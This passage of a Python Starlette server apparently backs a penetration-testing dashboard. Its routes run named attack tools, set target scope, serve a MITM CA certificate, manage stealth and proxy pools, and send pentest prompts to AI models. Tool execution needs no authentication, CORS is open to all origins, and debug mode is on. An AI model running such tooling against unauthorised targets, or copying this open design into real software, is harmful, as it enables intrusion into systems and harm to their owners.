        cat = t.get("category", "General")
        categories[cat] = categories.get(cat, 0) + 1
    return JSONResponse({
        "total": len(tools),
        "categories": categories,
        "tools": tools,
    })


async def artex_execute_tool_endpoint(request: Request):
    """Execute any of the 69 ARTEX-CC tools via local Streamable HTTP MCP."""
    tool_name = request.path_params.get("tool_name", "")
    try:
        body = await request.json()
    except Exception:
        body = {}
    arguments = body.get("arguments", {})
    if not isinstance(arguments, dict):
        arguments = {}

    start_time = time.perf_counter()
    res = _call_artex_mcp_tool(tool_name=tool_name, arguments=arguments)
    res["duration_ms"] = round((time.perf_counter() - start_time) * 1000, 2)
    status_code = 500 if ("error" in res and not res.get("success")) else 200
    return JSONResponse(res, status_code=status_code)


async def artex_engagement_endpoint(request: Request):
    """Create or update an ARTEX-CC engagement goal and set initial exploration goal."""
    try:
        body = await request.json()
    except Exception:
        return JSONResponse({"error": "JSON inválido"}, status_code=400)

    goal = (body.get("goal") or "").strip()
    description = (body.get("description") or "").strip()
    target_scope = (body.get("target") or "").strip()
    mode = body.get("mode", "create")

    if not goal:
        return JSONResponse({"error": "O campo 'goal' é obrigatório."}, status_code=400)

    if mode == "create":
        eng_res = _call_artex_mcp_tool(
            "create_engagement",
            {"goal": goal, **({"description": description} if description else {})},
        )
    else:
        eng_res = _call_artex_mcp_tool(
            "update_engagement",
            {"goal": goal, **({"description": description} if description else {})},
        )

    goal_res = _call_artex_mcp_tool("set_goals", {"goals": [goal]})
    scope_res = None
    if target_scope:
        kind = "cidr" if "/" in target_scope else ("root_domain" if "." in target_scope else "company")
        scope_res = _call_artex_mcp_tool(
            "add_task_scope",
            {"kind": kind, "value": target_scope, "reason": f"Escopo inicial definido no Dashboard: {goal}"},
        )

    return JSONResponse({
        "success": bool(eng_res.get("success")),
        "engagement_result": eng_res,
        "goal_result": goal_res,
        "scope_result": scope_res,
        "status": _get_artex_status(),
    })


async def artex_ca_cert_endpoint(request: Request):
    """Download the ARTEX-CC recording proxy MITM CA certificate."""
    ca_path = ARTEX_DATA / "traffic" / "_ca" / "mitmproxy-ca-cert.pem"
    if not ca_path.exists():
        return PlainTextResponse("Certificado CA do ARTEX-CC ainda não gerado.", status_code=404)
    return FileResponse(
        ca_path,
        media_type="application/x-pem-file",
        filename="artex-mitmproxy-ca-cert.pem",
    )


async def artex_antigravity_models_endpoint(request: Request):
    """Return all available Antigravity IDE/CLI models."""
    models = _get_antigravity_models()
    return JSONResponse({"total": len(models), "models": models})


async def artex_antigravity_chat_endpoint(request: Request):
    """Run an ARTEX-CC prompt using any Antigravity model (CLI or Antigravity IDE ConversationService)."""
    try:
        body = await request.json()
    except Exception:
        return JSONResponse({"error": "JSON inválido"}, status_code=400)
    prompt = body.get("prompt", "")
    model = body.get("model", "gemini-4-hydrogen-high")
    mode = body.get("mode", "cli")
    conv_id = body.get("conversation_id")
    res = _run_antigravity_pentest_prompt(
        prompt=prompt,
        model=model,
        conversation_id=conv_id,
        mode=mode,
    )
    status_code = 500 if res.get("error") and not res.get("success") else 200
    return JSONResponse(res, status_code=status_code)


routes = [
    Route("/", endpoint=index_endpoint, methods=["GET"]),
    Route("/api/info", endpoint=info_endpoint, methods=["GET"]),
    Route("/api/skills", endpoint=skills_endpoint, methods=["GET"]),
    Route("/api/tools", endpoint=tools_endpoint, methods=["GET"]),
    Route("/api/tools/abort", endpoint=abort_tool_endpoint, methods=["POST"]),
    Route("/api/tools/stress/status", endpoint=stress_status_endpoint, methods=["GET"]),
    Route("/api/tools/stress/report", endpoint=stress_report_endpoint, methods=["GET"]),
    Route("/api/tools/stress/append-docx", endpoint=stress_append_docx_endpoint, methods=["POST"]),
    Route("/api/reports/download-docx", endpoint=download_docx_endpoint, methods=["GET"]),
    Route("/api/stress-test/export-kit", endpoint=download_stress_kit_endpoint, methods=["GET"]),
    Route("/api/tools/{tool_name}/execute", endpoint=execute_tool_endpoint, methods=["POST"]),
    Route("/api/stealth/status", endpoint=stealth_status_endpoint, methods=["GET"]),
    Route("/api/stealth/configure", endpoint=stealth_configure_endpoint, methods=["POST"]),
    Route("/api/stealth/test", endpoint=stealth_test_endpoint, methods=["POST"]),
    Route("/api/proxy-pool/status", endpoint=proxy_pool_status_endpoint, methods=["GET"]),
    Route("/api/proxy-pool/configure", endpoint=proxy_pool_configure_endpoint, methods=["POST"]),
    Route("/api/proxy-pool/test", endpoint=proxy_pool_test_endpoint, methods=["POST"]),
    Route("/api/memory/timeline", endpoint=memory_timeline_endpoint, methods=["GET"]),
    Route("/api/memory/recall", endpoint=memory_recall_endpoint, methods=["GET"]),
    Route("/api/memory/remember", endpoint=memory_remember_endpoint, methods=["POST"]),
    Route("/api/memory/report", endpoint=memory_report_endpoint, methods=["GET"]),
    Route("/api/memory/clear", endpoint=memory_clear_endpoint, methods=["POST"]),
    Route("/api/rea/upload", endpoint=rea_upload_endpoint, methods=["POST"]),
    Route("/api/rea/pipeline", endpoint=rea_pipeline_endpoint, methods=["POST"]),
    Route("/api/rea/dispatch-prompt", endpoint=rea_dispatch_endpoint, methods=["POST"]),
    Route("/api/rea/export-copy", endpoint=rea_export_copy_endpoint, methods=["POST"]),
    Route("/api/rea/history", endpoint=rea_history_endpoint, methods=["GET"]),
    Route("/api/artex/status", endpoint=artex_status_endpoint, methods=["GET"]),
    Route("/api/artex/start", endpoint=artex_start_endpoint, methods=["POST"]),
    Route("/api/artex/stop", endpoint=artex_stop_endpoint, methods=["POST"]),
    Route("/api/artex/tools", endpoint=artex_tools_endpoint, methods=["GET"]),
    Route("/api/artex/tools/{tool_name}/execute", endpoint=artex_execute_tool_endpoint, methods=["POST"]),
    Route("/api/artex/engagement", endpoint=artex_engagement_endpoint, methods=["POST"]),
    Route("/api/artex/ca-cert", endpoint=artex_ca_cert_endpoint, methods=["GET"]),
    Route("/api/artex/antigravity/models", endpoint=artex_antigravity_models_endpoint, methods=["GET"]),
    Route("/api/artex/antigravity/chat", endpoint=artex_antigravity_chat_endpoint, methods=["POST"]),
    Mount("/static", app=StaticFiles(directory=str(STATIC_DIR)), name="static"),
]

middleware = [
    Middleware(
        CORSMiddleware,
        allow_origins=["*"],
        allow_methods=["*"],
        allow_headers=["*"],
    ),
]

app = Starlette(debug=True, routes=routes, middleware=middleware)
